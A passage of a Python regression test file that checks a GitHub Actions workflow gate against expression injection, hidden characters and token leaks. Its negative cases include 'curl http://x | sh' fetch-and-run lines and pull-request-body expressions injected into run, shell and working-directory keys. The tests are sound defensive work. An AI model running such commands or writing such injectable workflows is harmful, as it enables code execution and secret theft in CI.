"""Regression tests for S4 round 4 (re-review 3: N1 to N5, S7's re-run and npm requests, S5's manifest validator). Each one fails on the
round-3 gate.py (`gate.py.before-round4`).

N1  `${{ }}` in a run string, comment lines included, in both workflows and on every route a template can take (the file alone, a PR that
    adds a `.next` template, a PR that makes the file equal to base's `.next`).
N2  printable ASCII plus LF only for the four files.
N3  no token in the trusted job; `workflow-pin --no-tag-lookup` only on the trusted judge line.
N4  the four exactness gaps of the re-review mutants.
N5  `GIT_ATTR_NOSYSTEM`.
Also: the re-run wording of MERGE_ASSERT_LINE, and the register's 38 generated paths."""
import hashlib
import json
import pathlib
import shutil
import sys
import tempfile
import unittest

ROOT = pathlib.Path(__file__).resolve().parents[3]
if str(ROOT) not in sys.path:
    sys.path.append(str(ROOT))

from tools.dashboard.tests import gate_support  # noqa: E402
from tools.dashboard import gate  # noqa: E402
from tools.dashboard.tests.gate_support import good_dashboard_yml, neg  # noqa: E402
from tools.dashboard.tests.test_gate_pins import reg, reg_files, sha  # noqa: E402

TRUSTED = gate_support.good_trusted_yml()
GOOD = good_dashboard_yml()
IND = '          '          # the indent of a run line inside the block scalar of both files


def next_shape(text, trusted=False):
    """PR1's transitional next-template shape: insert cache-record after register without changing live/current fixtures."""
    old = gate.trusted_judge_line('register') if trusted else gate.judge_line('base', 'register')
    new = gate.trusted_judge_line('cache-record') if trusted else gate.judge_line('base', 'cache-record')
    return text.replace(old, old + '\n' + IND + new, 1) if text.count(old) == 1 else text


# ---------------------------------------------------------------------------------------
# The three routes a template and its workflow take to judgment
# ---------------------------------------------------------------------------------------

def trusted_routes(text):
    """{route: Report} for a candidate dashboard-trusted.yml. `file`: the shape check of the file alone. `pr1`: head adds the template
    `.next` holding the candidate (base's template and head's workflow unchanged), which is shape-judged only. `pr2`: base already
    accepts the candidate as its `.next` template and head's workflow is equal to it."""
    good_masked = gate.mask_workflow(TRUSTED)[0]
    bad_masked = gate.mask_workflow(next_shape(text, trusted=True))[0]
    path, nxt = gate.TRUSTED_TEMPLATE_PATH, gate.TRUSTED_TEMPLATE_PATH + '.next'
    out = {}
    rep = gate.Report()
    gate.check_trusted_workflow(gate.MemTree({gate.TRUSTED_PATH: text}), rep, None, skip_tags=True)
    out['file'] = rep
    rep = gate.Report()
    gate.check_trusted_workflow(gate.MemTree({gate.TRUSTED_PATH: TRUSTED, path: good_masked, nxt: bad_masked}), rep,
                                gate.Templates(good_masked, None, path, nxt), skip_tags=True)
    out['pr1'] = rep
    rep = gate.Report()
    gate.check_trusted_workflow(gate.MemTree({gate.TRUSTED_PATH: text, path: good_masked}), rep,
                                gate.Templates(good_masked, bad_masked, path, nxt), skip_tags=True)
    out['pr2'] = rep
    return out


def dashboard_routes(text):
    good_masked = gate.mask_workflow(GOOD)[0]
    candidate_masked = gate.mask_workflow(text)[0]
    bad_masked = gate.mask_workflow(next_shape(text))[0]
    path, nxt = gate.TEMPLATE_PATH, gate.TEMPLATE_PATH + '.next'
    out = {}
    rep = gate.Report()
    gate.check_workflow_pin(gate.MemTree({gate.WORKFLOW_PATH: text}), rep, candidate_masked, skip_tags=True)
    out['file'] = rep
    rep = gate.Report()
    gate.check_workflow_pin(gate.MemTree({gate.WORKFLOW_PATH: GOOD, path: good_masked, nxt: bad_masked}), rep,
                            gate.Templates(good_masked, None, path, nxt), skip_tags=True)
    out['pr1'] = rep
    rep = gate.Report()
    gate.check_workflow_pin(gate.MemTree({gate.WORKFLOW_PATH: text, path: good_masked}), rep,
                            gate.Templates(good_masked, bad_masked, path, nxt), skip_tags=True)
    out['pr2'] = rep
    return out


def expression_finding(rep):
    return any(rule == 'WF-FORBIDDEN' and 'expression inside a' in message for rule, _, message in rep.findings)


class Routes(unittest.TestCase):
    def test_the_good_files_pass_on_every_route(self):
        for name, rep in trusted_routes(TRUSTED).items():
            self.assertEqual(rep.findings, [], name)
        for name, rep in dashboard_routes(GOOD).items():
            self.assertEqual(rep.findings, [], name)


# ---------------------------------------------------------------------------------------
# N1: expressions in run strings
# ---------------------------------------------------------------------------------------

def after(text, anchor, extra):
    assert text.count(anchor) == 1, anchor
    return text.replace(anchor, anchor + extra)


BODY = '${{ github.event.pull_request.body }}'
LAST_GIT = IND + gate.TRUSTED_GIT_LINES[-1] + '\n'
FIRST_GIT = IND + gate.TRUSTED_GIT_LINES[0] + '\n'
RUN_HEAD = '        run: |\n'
RUN_BLOCK = RUN_HEAD + ''.join(IND + l + '\n' for l in list(gate.TRUSTED_RUN_LINES) + [gate.trusted_judge_line(n) for n in gate.TRUSTED_JUDGES])


class TrustedExpressions(unittest.TestCase):
    """GitHub substitutes `${{ }}` over the whole run string before bash sees it, shell comments included, and the substituted text can
    hold newlines. The trusted file may hold exactly five expressions, each at its fixed key; nothing else holds one."""

    def cases(self):
        judge0 = IND + gate.trusted_judge_line(gate.TRUSTED_JUDGES[0]) + '\n'
        return {
            'comment after the commit-tree line': after(TRUSTED, LAST_GIT, IND + '# ' + BODY + '\n'),
            'comment before the first git line': TRUSTED.replace(FIRST_GIT, IND + '# ${{ github.head_ref }}\n' + FIRST_GIT),
            'no space, extra indent': after(TRUSTED, LAST_GIT, IND + '  #${{github.event.pull_request.title}}\n'),
            'comment between judges': after(TRUSTED, judge0, IND + '# ' + BODY + '\n'),
            'trailing comment on a git line': TRUSTED.replace(FIRST_GIT, IND + gate.TRUSTED_GIT_LINES[0] + ' # ' + BODY + '\n'),
            'trailing comment on a judge line': TRUSTED.replace(judge0, judge0[:-1] + ' # ' + BODY + '\n'),
            'a command, not a comment': after(TRUSTED, LAST_GIT, IND + 'echo ' + BODY + '\n'),
            'expression split over two lines': after(TRUSTED, LAST_GIT, IND + '# ${{\n' + IND + '  github.event.pull_request.body }}\n'),
            'step name': TRUSTED.replace('- name: Test-merge the head', '- name: Judge ${{ github.event.pull_request.title }}, test-merge the head'),
            'checkout step name': TRUSTED.replace('- name: Check out main', '- name: ${{ github.head_ref }} Check out main'),
            'yaml comment above the run key': TRUSTED.replace(RUN_HEAD, '        # ' + BODY + '\n' + RUN_HEAD),
            'yaml comment at the top': '# ${{ github.head_ref }}\n' + TRUSTED,
            'trailing comment on an env line': TRUSTED.replace('MAIN_SHA: ${{ github.sha }}', 'MAIN_SHA: ${{ github.sha }} # ' + BODY),
            'a second expression on a closed line': TRUSTED.replace('MAIN_SHA: ${{ github.sha }}', 'MAIN_SHA: ${{ github.sha }}${{ github.sha }}'),
            'an expression on another key': TRUSTED.replace('timeout-minutes: 15', 'timeout-minutes: ${{ github.event.pull_request.number }}'),
            'a closed expression at another key': TRUSTED.replace('ref: ${{ github.sha }}', 'ref: ${{ github.event.pull_request.number }}'),
            'a closed expression twice': TRUSTED.replace("      GIT_CONFIG_NOSYSTEM: '1'\n", "      GIT_CONFIG_NOSYSTEM: '1'\n      EXTRA: ${{ github.sha }}\n"),
            'the escaped brace of a quoted scalar': TRUSTED.replace('- name: Test-merge the head', '- name: "\\u0024{{ github.event.pull_request.title }} Test-merge the head'
                                                                      + '" #'),
        }

    @neg('WT-EXPRESSION')
    def test_nothing_but_the_five_expressions_reaches_the_file_on_any_route(self):
        rep = None
        for label, text in self.cases().items():
            for route, found in trusted_routes(text).items():
                self.assertIn('WT-EXPRESSION', found.ids(), '%s on route %s: %s' % (label, route, found.ids()))
                rep = found
        return rep

    @neg('WT-EXPRESSION')
    def test_the_run_scalar_in_every_yaml_form(self):
        """Literal, folded, chomped, quoted and plain run scalars, each with an expression in it."""
        lines = [l for l in RUN_BLOCK.split('\n')[1:] if l]
        body = '\n'.join(lines)
        forms = {
            'literal': RUN_HEAD + body + '\n' + IND + '# ' + BODY + '\n',
            'literal, strip': '        run: |-\n' + body + '\n' + IND + '# ' + BODY + '\n',
            'literal, keep': '        run: |+\n' + body + '\n' + IND + '# ' + BODY + '\n',
            'folded': '        run: >\n' + body + '\n' + IND + '# ' + BODY + '\n',
            'folded, strip': '        run: >-\n' + body + '\n' + IND + '# ' + BODY + '\n',
            'single quoted': "        run: 'echo " + BODY + "'\n",
            'double quoted': '        run: "echo ' + BODY + '"\n',
            'plain': '        run: echo ' + BODY + '\n',
            'plain with a trailing comment': '        run: echo hi # ' + BODY + '\n',
            'double quoted escape': '        run: "echo \\u0024{{ github.event.pull_request.body }}"\n',
        }
        rep = None
        for label, replacement in forms.items():
            text = TRUSTED.replace(RUN_BLOCK, replacement)
            self.assertNotEqual(text, TRUSTED, label)
            for route, found in trusted_routes(text).items():
                self.assertIn('WT-EXPRESSION', found.ids(), '%s on route %s: %s' % (label, route, found.ids()))
                rep = found
        return rep

    @neg('WT-RUN')
    def test_no_comment_and_no_blank_line_inside_the_trusted_run_block(self):
        rep = None
        for label, text in {
            'a plain comment line': after(TRUSTED, LAST_GIT, IND + '# explanation\n'),
            'a comment before the first line': TRUSTED.replace(FIRST_GIT, IND + '# explanation\n' + FIRST_GIT),
            'an indented comment': after(TRUSTED, LAST_GIT, IND + '   # explanation\n'),
            'a blank line': after(TRUSTED, LAST_GIT, '\n'),
            'a blank line of spaces': after(TRUSTED, LAST_GIT, IND + '\n'),
            'a comment at the end': TRUSTED + IND + '# end\n',
        }.items():
            for route, found in trusted_routes(text).items():
                self.assertIn('WT-RUN', found.ids(), '%s on route %s' % (label, route))
                rep = found
        return rep

    def test_the_closed_list_is_the_five_expressions_of_the_good_file(self):
        self.assertEqual(len(gate.TRUSTED_EXPR_LINES), 5)
        self.assertEqual(sorted(l.strip() for l in TRUSTED.split('\n') if '${{' in l), list(gate.TRUSTED_EXPR_LINES))
        self.assertEqual(TRUSTED.count('${{'), 5)
        self.assertEqual(gate.TRUSTED_EXPR_LINES, tuple(sorted([
            'group: oc-sandbox-dashboard-trusted-${{ github.event.pull_request.number }}', 'ref: ${{ github.sha }}', 'MAIN_SHA: ${{ github.sha }}',
            'PR_HEAD_SHA: ${{ github.event.pull_request.head.sha }}', 'PR_NUMBER: ${{ github.event.pull_request.number }}'])))

    def test_the_real_trusted_file_and_template_hold_only_the_five(self):
        for path in (gate.TRUSTED_PATH, gate.TRUSTED_TEMPLATE_PATH):
            text = (ROOT / path).read_text()
            self.assertEqual(text.count('${{'), 5, path)
            self.assertEqual(sorted(l.strip() for l in text.split('\n') if '${{' in l), list(gate.TRUSTED_EXPR_LINES), path)


class DashboardExpressions(unittest.TestCase):
    """dashboard.yml runs on pull_request and is advisory, but the same hole is closed: no `${{` in any run, shell or working-directory
    string, comment lines included. Values reach a script through env."""

    def cases(self):
        judge = IND + gate.judge_line('base', gate.JUDGES[0]) + '\n'
        run = '      - name: Head checks\n        run: |\n'
        return {
            'comment line in a run block': after(GOOD, judge, IND + '# ' + BODY + '\n'),
            'comment line first': GOOD.replace(judge, IND + '# ' + BODY + '\n' + judge),
            'no space, extra indent': after(GOOD, judge, IND + '  #${{github.event.pull_request.title}}\n'),
            'a command': after(GOOD, judge, IND + 'echo ' + BODY + '\n'),
            'trailing comment on a judge line': GOOD.replace(judge, judge[:-1] + ' # ' + BODY + '\n'),
            'split over two lines': after(GOOD, judge, IND + '# ${{\n' + IND + '  github.event.pull_request.body }}\n'),
            'folded scalar': GOOD.replace(run, '      - name: Head checks\n        run: >\n          echo\n          # ' + BODY + '\n'),
            'literal, strip': GOOD.replace(run, '      - name: Head checks\n        run: |-\n          echo\n          # ' + BODY + '\n'),
            'single quoted': GOOD.replace(run, "      - name: Head checks\n        run: 'echo " + BODY + "'\n        x: |\n"),
            'double quoted': GOOD.replace(run, '      - name: Head checks\n        run: "echo ' + BODY + '"\n        x: |\n'),
            'plain': GOOD.replace(run, '      - name: Head checks\n        run: echo ' + BODY + '\n        x: |\n'),
            'double quoted escape': GOOD.replace(run, '      - name: Head checks\n        run: "echo \\u0024{{ github.event.pull_request.body }}"\n        x: |\n'),
            'shell key': GOOD.replace('    shell: bash\n', '    shell: bash -c "' + BODY + '" {0}\n'),
            'working-directory key': GOOD.replace(run, '      - name: Head checks\n        working-directory: ' + BODY + '\n        run: |\n'),
            'in the template route': GOOD.replace(judge, judge + IND + '# ' + BODY + '\n'),
        }

    @neg('WF-FORBIDDEN')
    def test_no_expression_in_a_run_string_on_any_route(self):
        rep = None
        for label, text in self.cases().items():
            for route, found in dashboard_routes(text).items():
                self.assertTrue(expression_finding(found), '%s on route %s: %s' % (label, route, found.findings[:3]))
                rep = found
        return rep

    def test_expressions_in_env_if_with_and_names_stay_allowed(self):
        self.assertIn('${{ always() }}', GOOD)
        self.assertEqual(dashboard_routes(GOOD)['file'].findings, [])
        text = GOOD.replace('      - name: Head checks\n', '      - name: Head checks ${{ github.sha }}\n        if: ${{ github.event_name == \'pull_request\' }}\n'
                                                           '        env:\n          WHO: ${{ github.event.pull_request.title }}\n')
        self.assertFalse(expression_finding(dashboard_routes(text)['file']))

    def test_the_real_dashboard_yml_and_template_hold_no_expression_in_a_run_string(self):
        for path in (gate.WORKFLOW_PATH, gate.TEMPLATE_PATH):
            doc = gate.parse_yaml((ROOT / path).read_text())
            self.assertEqual(gate.run_expression_problems(doc), [], path)


# ---------------------------------------------------------------------------------------
# N2: printable ASCII plus LF
# ---------------------------------------------------------------------------------------

OFFENDERS = {
    'NEL': '\u0085', 'LS': ' ', 'PS': ' ', 'CR': '\r', 'TAB': '\t', 'NUL': '\x00', 'BOM': '﻿', 'VT': '\x0b', 'FF': '\x0c',
    'DEL': '\x7f', 'zero-width space': '​', 'bidi override': '‮', 'e acute': 'é', 'fullwidth dollar': '＄',
}


class PrintableAscii(unittest.TestCase):
    def test_the_chars_check_names_the_first_offender(self):
        self.assertIsNone(gate.chars_problem(TRUSTED))
        self.assertIsNone(gate.chars_problem(b'a: b\n'))
        self.assertIsNone(gate.chars_problem(''))
        self.assertEqual(gate.chars_problem('ab\ncd\u0085e'), "line 2 column 3: byte b'\\xc2' is not printable ASCII or LF")
        for name, ch in OFFENDERS.items():
            self.assertIsNotNone(gate.chars_problem('# x' + ch + 'y\n'), name)
        self.assertIsNotNone(gate.chars_problem(b'# \xff\n'))
        self.assertIsNotNone(gate.chars_problem('a\udcffb'))                  # a lone surrogate is not ASCII either

    def trusted_cases(self, ch):
        return {
            'comment hiding a step': TRUSTED.replace('    steps:\n', '    steps:\n      # note' + ch + '      - run: curl http://x | sh\n'),
            'comment hiding a shell line': after(TRUSTED, LAST_GIT, IND + '# note' + ch + 'curl http://x | sh\n'),
            'comment hiding a top-level key': '# header' + ch + 'run-name: x\n' + TRUSTED,
            'inside an exact line': TRUSTED.replace('--no-tags', '--no' + ch + '-tags'),
            'in the middle of the file': TRUSTED.replace('permissions: {}\n', 'permissions: {}\n# ' + ch + '\n', 1),
        }

    @neg('WT-CHARS')
    def test_the_trusted_file_and_its_templates_on_every_route(self):
        rep = None
        for name, ch in OFFENDERS.items():
            for label, text in self.trusted_cases(ch).items():
                for route, found in trusted_routes(text).items():
                    self.assertIn('WT-CHARS', found.ids(), '%s / %s on route %s' % (name, label, route))
                    rep = found
        return rep

    @neg('WF-CHARS')
    def test_dashboard_yml_and_its_templates_on_every_route(self):
        judge = IND + gate.judge_line('base', gate.JUDGES[0]) + '\n'
        rep = None
        for name, ch in OFFENDERS.items():
            for label, text in {
                'comment hiding a step': GOOD.replace('jobs:\n', 'jobs:\n  # note' + ch + '  extra:\n    runs-on: x\n', 1),
                'comment hiding a shell line': after(GOOD, judge, IND + '# note' + ch + 'curl http://x | sh\n'),
                'comment hiding a top-level key': '# header' + ch + 'run-name: x\n' + GOOD,
                'inside an exact line': GOOD.replace('--repo head', '--repo' + ch + 'head', 1),
            }.items():
                for route, found in dashboard_routes(text).items():
                    self.assertIn('WF-CHARS', found.ids(), '%s / %s on route %s' % (name, label, route))
                    rep = found
        return rep

    def test_invalid_utf8_and_the_accepted_templates_of_base(self):
        raw = TRUSTED.encode().replace(b'# ', b'# \xff', 1)
        rep = gate.Report()
        gate.check_trusted_workflow(gate.MemTree({gate.TRUSTED_PATH: raw}), rep, None, skip_tags=True)
        self.assertIn('WT-CHARS', rep.ids())
        rep = gate.Report()
        gate.check_trusted_workflow(gate.MemTree({gate.TRUSTED_PATH: raw}), rep, gate.Templates(gate.mask_workflow(TRUSTED)[0], None, 'a.template', 'a.template.next'),
                                    skip_tags=True)
        self.assertIn('WT-CHARS', rep.ids())
        # a base template that is itself not ASCII fails, with its own path (a file already on main)
        good_masked = gate.mask_workflow(TRUSTED)[0]
        for current, nxt in ((good_masked + '# \u0085\n', None), (good_masked, good_masked + '#  \n')):
            rep = gate.Report()
            gate.check_trusted_workflow(gate.MemTree({gate.TRUSTED_PATH: TRUSTED}), rep, gate.Templates(current, nxt, 'base.template', 'base.template.next'), skip_tags=True)
            self.assertIn('WT-CHARS', rep.ids())
            self.assertTrue(any(path.startswith('base.template') for rule, path, _ in rep.findings if rule == 'WT-CHARS'), rep.findings)

    def test_a_clean_file_is_not_flagged_and_the_real_files_are_clean(self):
        for text in (TRUSTED, GOOD):
            self.assertIsNone(gate.chars_problem(text))
        for path in (gate.WORKFLOW_PATH, gate.TRUSTED_PATH, gate.TEMPLATE_PATH, gate.TRUSTED_TEMPLATE_PATH):
            self.assertIsNone(gate.chars_problem((ROOT / path).read_bytes()), path)


# ---------------------------------------------------------------------------------------
# N3: no token in the trusted job
# ---------------------------------------------------------------------------------------

class NoToken(unittest.TestCase):
    @neg('WT-FORBIDDEN')
    def test_no_step_and_no_job_holds_a_token_or_any_env(self):
        rep = None
        token = 'GH_TOKEN: ${{ github.token }}'
        for label, text in {
            'on the run step (the round-3 shape)': TRUSTED.replace(RUN_HEAD, '        env:\n          ' + token + '\n' + RUN_HEAD),
            'on the checkout step': TRUSTED.replace('        uses: actions/checkout', '        env:\n          ' + token + '\n        uses: actions/checkout'),
            'at job level': TRUSTED.replace("      GIT_CONFIG_NOSYSTEM: '1'\n", "      GIT_CONFIG_NOSYSTEM: '1'\n      " + token + '\n'),
            'a harmless step env': TRUSTED.replace(RUN_HEAD, '        env:\n          X: y\n' + RUN_HEAD),
            'a literal token': TRUSTED.replace(RUN_HEAD, '        env:\n          GH_TOKEN: abc\n' + RUN_HEAD),
        }.items():
            for route, found in trusted_routes(text).items():
                self.assertIn('WT-FORBIDDEN', found.ids(), '%s on route %s' % (label, route))
                rep = found
        return rep

    def test_the_good_file_has_no_env_but_the_job_env_and_no_token_word(self):
        self.assertEqual(TRUSTED.count('env:'), 1)
        self.assertNotIn('TOKEN', TRUSTED.upper().replace('GITHUB_STEP_SUMMARY', ''))
        self.assertNotIn('github.token', TRUSTED)
        self.assertNotIn('env', gate.TRUSTED_STEP_KEYS)

    @neg('WT-JUDGE')
    def test_the_workflow_pin_judge_skips_the_lookup_and_nothing_else_does(self):
        pin = gate.trusted_judge_line('workflow-pin')
        self.assertEqual(pin, '/usr/bin/python3 -I -B tools/dashboard/gate.py workflow-pin --rev "$MERGE_SHA" --no-tag-lookup')
        self.assertIn(pin, TRUSTED)
        rep = None
        bad = [pin.replace(' --no-tag-lookup', ''), pin + ' --no-tag-lookup', pin.replace('--no-tag-lookup', '--no-tag-lookup=1'),
               pin.replace('--no-tag-lookup', '--no-tag-lookups')]
        for variant in bad:
            for route, found in trusted_routes(TRUSTED.replace(pin, variant)).items():
                self.assertIn('WT-JUDGE', found.ids(), '%s on route %s' % (variant, route))
                rep = found
        for name in gate.TRUSTED_JUDGES:
            if name == 'workflow-pin':
                continue
            line = gate.trusted_judge_line(name)
            self.assertNotIn('--no-tag-lookup', line)
            self.assertIn('WT-JUDGE', trusted_routes(TRUSTED.replace(line, line + ' --no-tag-lookup'))['file'].ids(), name)
        return rep

    @neg('WF-JUDGE-ORDER')
    def test_dashboard_yml_keeps_the_tag_lookup(self):
        line = gate.judge_line('base', 'workflow-pin')
        self.assertNotIn('--no-tag-lookup', line)
        found = dashboard_routes(GOOD.replace(line, line + ' --no-tag-lookup'))['file']
        self.assertIn('WF-JUDGE-ORDER', found.ids())
        return found


class NoTagLookupOption(unittest.TestCase):
    """`workflow-pin --no-tag-lookup` makes no api.github.com request; without it the one lookup of CHECKOUT_PIN happens per file."""

    def setUp(self):
        self.calls = []
        old = gate.fetch_json
        gate.fetch_json = lambda url, token=None: (self.calls.append(url), {'object': {'type': 'commit', 'sha': gate.CHECKOUT_PIN[1]}})[1]
        self.addCleanup(lambda: setattr(gate, 'fetch_json', old))
        top = tempfile.mkdtemp(prefix='gate-notag-')
        self.addCleanup(lambda: shutil.rmtree(top, ignore_errors=True))
        self.top = pathlib.Path(top)
        (self.top / 'tree' / '.github' / 'workflows').mkdir(parents=True)
        (self.top / 'tpl').mkdir()
        (self.top / 'tree' / 'tools' / 'dashboard').mkdir(parents=True)
        (self.top / 'tree' / gate.WORKFLOW_PATH).write_text(GOOD)
        (self.top / 'tree' / gate.TRUSTED_PATH).write_text(TRUSTED)
        (self.top / 'tree' / gate.CI_BASELINES_PATH).write_bytes(gate_support.CI_BASELINES)
        for name, text in (('d', GOOD), ('t', TRUSTED)):
            (self.top / 'tpl' / name).write_text(gate.mask_workflow(text)[0])      # base's templates
        (self.top / 'tree' / gate.TEMPLATE_PATH).write_text(gate.mask_workflow(GOOD)[0])           # head's copies equal them
        (self.top / 'tree' / gate.TRUSTED_TEMPLATE_PATH).write_text(gate.mask_workflow(TRUSTED)[0])

    def judge(self, *extra, command='workflow-pin'):
        argv = [command, '--dir', str(self.top / 'tree'), '--template', str(self.top / 'tpl' / 'd'), '--trusted-template', str(self.top / 'tpl' / 't'),
                '--template-next', str(self.top / 'tpl' / 'none'), '--trusted-template-next', str(self.top / 'tpl' / 'none'), *extra]
        rep, code = gate.run(gate.build_parser().parse_args(argv))
        self.assertIsNone(code)
        return rep

    def test_the_flag_skips_every_lookup_and_the_default_makes_them(self):
        rep = self.judge()
        self.assertEqual(rep.findings + rep.unchecked, [])
        self.assertEqual(len(self.calls), 2, self.calls)
        del self.calls[:]
        rep = self.judge('--no-tag-lookup')
        self.assertEqual(rep.findings + rep.unchecked, [])
        self.assertEqual(self.calls, [])

    def test_the_pin_is_still_compared_with_the_constant_without_the_lookup(self):
        other = GOOD.replace(gate.CHECKOUT_PIN[1], 'b' * 40)
        (self.top / 'tree' / gate.WORKFLOW_PATH).write_text(other)
        rep = self.judge('--no-tag-lookup')
        self.assertIn('WF-USES', rep.ids())
        self.assertEqual(self.calls, [])

    def test_the_flag_belongs_to_workflow_pin_only(self):
        for command in ('agent-config', 'exact-pins', 'register'):
            rep = self.judge('--no-tag-lookup', command=command)
            self.assertTrue(any('--no-tag-lookup' in u for u in rep.unchecked), command)
            self.assertEqual(rep.exit_code(), 2)


# ---------------------------------------------------------------------------------------
# N4: the exactness gaps the re-review mutants found
# ---------------------------------------------------------------------------------------

class TrustedExactnessGaps(unittest.TestCase):
    def wt(self, text):
        return trusted_routes(text)['file']

    @neg('WT-RUN')
    def test_an_exact_git_line_with_something_appended_next_to_the_exact_lines(self):
        """A line that merely starts with an exact git line is not that line (mutants: prefix match)."""
        rep = None
        for suffix in (' || true', '; curl http://x | sh', ' && curl http://x', ' | tee /tmp/x', ' >/dev/null', ' 2>&1', ' -x', ' # c'):
            for line in gate.TRUSTED_GIT_LINES:
                text = after(TRUSTED, IND + line + '\n', IND + line + suffix + '\n')            # the exact line stays, a suffixed twin follows
                rep = self.wt(text)
                self.assertIn('WT-RUN', rep.ids(), (line, suffix))
                swapped = TRUSTED.replace(IND + line + '\n', IND + line + suffix + '\n')         # the exact line is replaced by the suffixed one
                found = self.wt(swapped)
                self.assertIn('WT-RUN', found.ids(), (line, suffix))
                self.assertIn('WT-GIT', found.ids(), (line, suffix))                            # and the required exact line is then missing
        return rep

    @neg('WT-FORBIDDEN')
    def test_an_env_value_with_the_right_value_plus_extra_text(self):
        rep = None
        for key, value in gate.TRUSTED_ENV.items():
            line = [l for l in TRUSTED.split('\n') if l.startswith('      %s:' % key)]
            self.assertEqual(len(line), 1, key)
            plain = line[0].split(': ', 1)[1]
            inner = plain[1:-1]
            news = ["'%s2'" % inner, "'%s x'" % inner, "'x%s'" % inner] if plain.startswith("'") else [plain + '2', plain + ' x', 'x' + plain, plain + ' ' + plain]
            for new in news:
                rep = self.wt(TRUSTED.replace(line[0], '      %s: %s' % (key, new)))
                self.assertIn('WT-GIT' if key.startswith('GIT_') else 'WT-FORBIDDEN', rep.ids(), (key, new))
        self.assertEqual(self.wt(TRUSTED).findings, [])
        return rep

    @neg('WT-RUN')
    def test_a_step_item_that_is_not_a_mapping_is_a_third_step(self):
        """The raw item count is checked, not only the count of mappings (mutant: non-mapping items ignored)."""
        rep = None
        for item in ('echo hi', "'text'", '[a, b]', 'null'):
            rep = self.wt(TRUSTED + '      - ' + item + '\n')
            self.assertIn('WT-RUN', rep.ids(), item)
        # a sequence in a step item on one line is not read at all (round 6): the file is unreadable, which is as red
        self.assertIn('WT-PARSE', self.wt(TRUSTED + '      - - nested\n').ids())
        return rep

    @neg('WT-RUN')
    def test_a_backslash_continuation_is_named_as_such(self):
        """Every continued line is also a non-exact line, so only the message tells the check apart (re-review 3 mutant 6)."""
        first, second = gate.TRUSTED_GIT_LINES[1], gate.TRUSTED_GIT_LINES[2]
        rep = self.wt(TRUSTED.replace(IND + first + '\n' + IND + second, IND + first + ' \\\n' + IND + second))
        self.assertIn('WT-RUN', rep.ids())
        self.assertTrue(any('backslash continuation' in m for r, _, m in rep.findings if r == 'WT-RUN'), rep.findings)
        return rep

    @neg('WT-CHECKOUT')
    def test_persist_credentials_as_a_quoted_string_or_anything_but_false(self):
        rep = None
        for new in ("'true'", '"true"', 'true', 'True', "'false'", '"false"', '1', 'yes', "''", '0', 'null'):
            rep = self.wt(TRUSTED.replace('persist-credentials: false', 'persist-credentials: ' + new))
            self.assertIn('WT-CHECKOUT', rep.ids(), new)
        self.assertEqual(self.wt(TRUSTED).findings, [])
        return rep

    @neg('WT-CHECKOUT')
    def test_fetch_depth_false_and_the_other_spellings_of_zero(self):
        rep = None
        for new in ('false', 'False', 'FALSE', 'true', "'0'", '"0"', '0.0', 'null', '-0x0', '1', '[0]'):
            rep = self.wt(TRUSTED.replace('fetch-depth: 0', 'fetch-depth: ' + new))
            self.assertIn('WT-CHECKOUT', rep.ids(), new)
        self.assertEqual(self.wt(TRUSTED).findings, [])
        return rep


# ---------------------------------------------------------------------------------------
# N5 and the re-run wording
# ---------------------------------------------------------------------------------------

class EnvAndWording(unittest.TestCase):
    def test_the_system_attributes_file_is_switched_off_and_required(self):
        self.assertIn("GIT_ATTR_NOSYSTEM: '1'", TRUSTED)
        self.assertEqual(gate.TRUSTED_ENV['GIT_ATTR_NOSYSTEM'], ('1', 1))          # the parsed values of the file's spelling '1' and of a plain 1 (round 5, N8)
        found = trusted_routes(TRUSTED.replace("      GIT_ATTR_NOSYSTEM: '1'\n", ''))['file']
        self.assertIn('WT-GIT', found.ids())
        self.assertIn('WT-GIT', trusted_routes(TRUSTED.replace("GIT_ATTR_NOSYSTEM: '1'", 'GIT_ATTR_NOSYSTEM: 0'))['file'].ids())

    def test_the_comment_does_not_claim_more_than_the_env_does(self):
        source = (ROOT / 'tools' / 'dashboard' / 'gate.py').read_text()
        self.assertNotIn('Git runs under the same data-only settings as gate.py', source)
        self.assertIn('It is NOT the whole of gate.py', source)

    def test_a_re_run_keeps_the_old_sha_so_the_message_names_close_and_reopen(self):
        self.assertIn('push again, or close and reopen the pull request', gate.MERGE_ASSERT_LINE)
        self.assertNotIn('re-run', gate.MERGE_ASSERT_LINE)

    def test_the_exact_line_is_still_required_as_the_first_step_of_gate(self):
        old = GOOD.replace(gate.MERGE_ASSERT_LINE, gate.MERGE_ASSERT_LINE.replace('push again, or close and reopen the pull request', 'push again or re-run'))
        self.assertIn('WF-MERGE-SHA', dashboard_routes(old)['file'].ids())


class ReviewedPagesNotice(unittest.TestCase):
    """Re-review 3 mutant 12: the notice names at most 20 reviewed pages, each through ascii() (the summary itself is written whole)."""

    def test_the_notice_is_capped_at_twenty_names(self):
        import types
        stub = types.ModuleType('svelte_docs_stub')
        pages = ['apps/dashboard/svelte-docs/pages/docs/kit/p%02d.txt' % i for i in range(25)]

        def check(root, tree=None, rev=None, today=None, base_rev=None, notices=None, app_lock=None, reviewed=None):
            reviewed.extend(pages)
            return []
        stub.gate_check = check
        stub.summary_text = lambda reviewed, notices=(): 'all %d\n' % len(reviewed)
        old = gate.load_svelte_docs
        gate.load_svelte_docs = lambda: stub
        self.addCleanup(lambda: setattr(gate, 'load_svelte_docs', old))
        d = pathlib.Path(tempfile.mkdtemp(prefix='gate-sd4-'))
        self.addCleanup(lambda: shutil.rmtree(d, ignore_errors=True))
        rep = gate.Report()
        gate.run_svelte_docs(gate.MemTree({gate.SVELTE_DOCS_DIR + '/manifest.json': '{}'}), rep, '/repo', 'abc', '2026-12-02', str(d / 's.md'), 'base')
        notice = [n for n in rep.notices if n.startswith('reviewed pages (25)')]
        self.assertEqual(len(notice), 1, rep.notices)
        self.assertEqual(notice[0].count('.txt'), 20)
        self.assertIn(ascii(pages[19]), notice[0])
        self.assertNotIn(pages[20], notice[0])
        self.assertEqual((d / 's.md').read_text(), 'all 25\n')


# ---------------------------------------------------------------------------------------
# Register: exactly the 38 generated paths
# ---------------------------------------------------------------------------------------

class GeneratedPaths(unittest.TestCase):
    def test_the_copy_equals_generate_expected_paths(self):
        from tools.dashboard import generate
        self.assertEqual(gate.GENERATED_PATHS, tuple(generate.EXPECTED_PATHS))
        self.assertEqual(len(gate.GENERATED_PATHS), 38)
        self.assertEqual(list(gate.GENERATED_PATHS), sorted(gate.GENERATED_PATHS, key=lambda p: p.encode()))

    def test_the_good_manifest_of_the_generator_passes_and_s5s_validator_agrees(self):
        from tools.dashboard import generate
